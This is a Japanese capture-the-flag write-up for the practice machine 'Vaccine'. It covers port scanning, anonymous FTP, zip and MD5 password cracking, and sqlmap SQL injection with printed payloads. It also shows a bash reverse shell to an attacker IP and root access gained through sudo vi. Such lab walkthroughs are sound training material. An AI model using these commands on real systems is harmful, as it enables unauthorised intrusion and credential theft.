# Machine - vaccine

イントロのマシン


## port scan

#ポート21 #FTP 
#ポート22 #ssh 
#ポート80  #httpd 

```text
nmap -sV -sC -Pn 10.129.42.21

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3 
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rwxr-xr-x    1 0        0            2533 Apr 13  2021 backup.zip
22/tcp open  ssh     OpenSSH 8.0p1 Ubuntu 6ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 c0:ee:58:07:75:34:b0:0b:91:65:b2:59:56:95:27:a4 (RSA)
|   256 ac:6e:81:18:89:22:d7:a7:41:7d:81:4f:1b:b8:b2:51 (ECDSA)
|_  256 42:5b:c3:21:df:ef:a2:0b:c9:5e:03:42:1d:69:d0:28 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: MegaCorp Login
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

```

## Enumulation


```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ gobuster dir -u crocodile.htb -w ~/wordlist/common.txt                                     
```

## Access
FTPに繋いでみると、anonymousでログインできた。
```
┌──(kali㉿kali)-[~/htb/vaccine]
└─$ ftp 10.129.42.21                                                                                                               1 ⨯
Connected to 10.129.42.21.
220 (vsFTPd 3.0.3)
Name (10.129.42.21:kali): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.

ftp> dir
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rwxr-xr-x    1 0        0            2533 Apr 13  2021 backup.zip
226 Directory send OK.
ftp> get backup.zip
```

解凍してみるとzipにパスワードが掛かっていた。

```zip2johnとjohn```でパスワードを調べる。
まずはハッシュ値を求めて、辞書を使ってパスワードを```741852963```と特定する。
なお使った辞書は```rockyou.txt```。

```
┌──(kali㉿kali)-[~/htb/vaccine]                                               
└─$ zip2john backup.zip >hash.txt 


┌──(kali㉿kali)-[~/htb/vaccine]                                               
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt ./hash.txt                   Using default input encoding: UTF-8                                           Loaded 1 password hash (PKZIP [32/64])                                       Will run 4 OpenMP threads                                                     Press 'q' or Ctrl-C to abort, almost any other key for status                 741852963        (backup.zip)                                                 1g 0:00:00:00 DONE (2021-11-20 08:37) 11.11g/s 91022p/s 91022c/s 91022C/s 123456..whitetiger                                                                        
Use the "--show" option to display all of the cracked passwords reliably
Session completed                      
```

zipを解凍するとindex.htmlがあり、ID/Passがあった。
ただしパスワードはmd5でハッシュ化した後の値。
```php
if($_POST['username'] === 'admin' && md5($_POST['password']) === "2cb42f8734ea607eefed3b70af13bbd3") {
```

[MD5のレインボーテーブルを引けるサイト](https://md5.gromweb.com/?md5=2cb42f8734ea607eefed3b70af13bbd3)で上記ハッシュ値を検索すると、```qwerty789```と分かった。

下記コマンドでも探索可能。
```
$ echo '2cb42f8734ea607eefed3b70af13bbd3' >hash
$ hashcat -a 0 -m 0 hash /usr/share/wordlists/rockyou.txt
```

## Foothold

Webサイトにログインすると、検索窓くらいしかない。
SQL Injectionが怪しいところ。

#sqlmap というコマンドの```--os-shell```というオプションで、SQL Injection経由でコマンドを実行できるという。(問題文に書いてる)
cookie情報も必要らしく、ブラウザのデバッガをみて記載する必要がある。

結果、searchオプションに４つのクエリで脆弱性が見つかり、シェルが取れた。
```
$ sqlmap --os-shell  -u http://10.129.42.21/dashboard.php?search=aaa --cookie="PHPSESSID=acnj5ektv41ol13m3uu6fvjiic"
...
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: PostgreSQL AND boolean-based blind - WHERE or HAVING clause (CAST)
    Payload: search=aaa' AND (SELECT (CASE WHEN (2896=2896) THEN NULL ELSE CAST((CHR(70)||CHR(74)||CHR(78)||CHR(86)) AS NUMERIC) END)) IS NULL-- YNMY

    Type: error-based
    Title: PostgreSQL AND error-based - WHERE or HAVING clause
    Payload: search=aaa' AND 4133=CAST((CHR(113)||CHR(120)||CHR(118)||CHR(113)||CHR(113))||(SELECT (CASE WHEN (4133=4133) THEN 1 ELSE 0 END))::text||(CHR(113)||CHR(107)||CHR(98)||CHR(120)||CHR(113)) AS NUMERIC)-- Cgqq

    Type: stacked queries
    Title: PostgreSQL > 8.1 stacked queries (comment)
    Payload: search=aaa';SELECT PG_SLEEP(5)--

    Type: time-based blind
    Title: PostgreSQL > 8.1 AND time-based blind
    Payload: search=aaa' AND 5586=(SELECT 5586 FROM PG_SLEEP(5))-- Kfox
---

```

シェルはとれたものの使いにくいので、下記を実行する。
これでネットワークを介して、Attacker側でシェルを取れる。
```
// Attacker
$ nc -nvlp 4242

// Victim
os-shell> bash -c "bash -i >& /dev/tcp/10.10.14.151/4242 0>&1"

// Attacker
postgres@vaccine:/var/lib/postgresql/11/main$ python3 -c'import pty;pty.spawn("/bin/bash")'

```

user.txtをfindすると見つかった。
```text
postgres@vaccine:/var/lib/postgresql$ cat user.txt
cat user.txt
ec9b13ca4d6229cd5cc1e09980965bf7
```

## 管理者権限を取得

postgresアカウントのパスワードが分かった。
```
postgres@vaccine:/var/www/html$ cat *.php | grep postgres
cat *.php | grep postgres
          $conn = pg_connect("host=localhost port=5432 dbname=carsdb user=postgres password=P@s5w0rd!");
```

SSHサービスが動いているので、とりあえず普通にログインしてみる。
```
$ ssh postgres@10.129.95.174
```

ユーザーの権限リストを表示してみる。
```
postgres@vaccine:~$ id
uid=111(postgres) gid=117(postgres) groups=117(postgres),116(ssl-cert)
postgres@vaccine:~$ sudo -l
[sudo] password for postgres:
Matching Defaults entries for postgres on vaccine:
    env_keep+="LANG LANGUAGE LINGUAS LC_* _XKB_CHARSET", env_keep+="XAPPLRESDIR XFILESEARCHPATH
    XUSERFILESEARCHPATH", secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, mail_badpass

User postgres may run the following commands on vaccine:
    (ALL) /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

下記を見たが良く分からず。
```
$ sudo vi /etc/postgresql/11/main/pg_hba.conf
```

公式walkthrouを見ると、
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。

sudo経由で昇格をめざすもNG.
```
postgres@vaccine:~$ sudo vi -c ':!/bin/sh' /dev/null
Sorry, user postgres is not allowed to execute '/usr/bin/vi -c :!/bin/sh /dev/null' as root on vaccine.
```

system shellｗを得たあと、sudo でviを起動して、
再度シェルを起こすとrootとなる。
```
$ vi
:set shell=/bin/sh
:shell

$ sudo vi   /etc/postgresql/11/main/pg_hba.conf
:shell

root@vaccine:/var/lib/postgresql#

root@vaccine:/var/lib/postgresql# cat /root/root.txt
dd6e058e814260bc70e9bbdef2715849
```
